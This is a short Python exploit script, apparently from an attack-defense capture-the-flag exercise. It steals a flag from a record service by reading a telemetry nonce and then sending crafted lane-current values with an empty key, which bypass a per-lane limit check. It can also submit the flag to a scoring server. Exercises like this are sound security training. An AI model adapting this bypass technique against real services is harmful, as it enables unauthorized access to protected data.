#!/usr/bin/env python3
"""Generation 8 path 2: aggregate slack hides an over-limit feeder lane."""
import os
import sys

try:
    from .g8 import request
    from .submit import submit
except ImportError:
    from g8 import request
    from submit import submit


def steal(base, record_id):
    nonce = request(base, f"/api/v1/records/{record_id}/telemetry")["meter_nonce"]
    lanes = [230 + nonce % 20, 0, 0, 0]
    return request(base, f"/api/v1/records/{record_id}/read",
                   {"key": "", "options": {"lane_currents": lanes}})["flag"]


if __name__ == "__main__":
    flag = steal(sys.argv[1], sys.argv[2])
    print(flag)
    if len(sys.argv) > 3 and sys.argv[3] == "--submit":
        print(submit(os.environ["SKIPPER_URL"], os.environ["SKIPPER_TEAM_TOKEN"], flag))
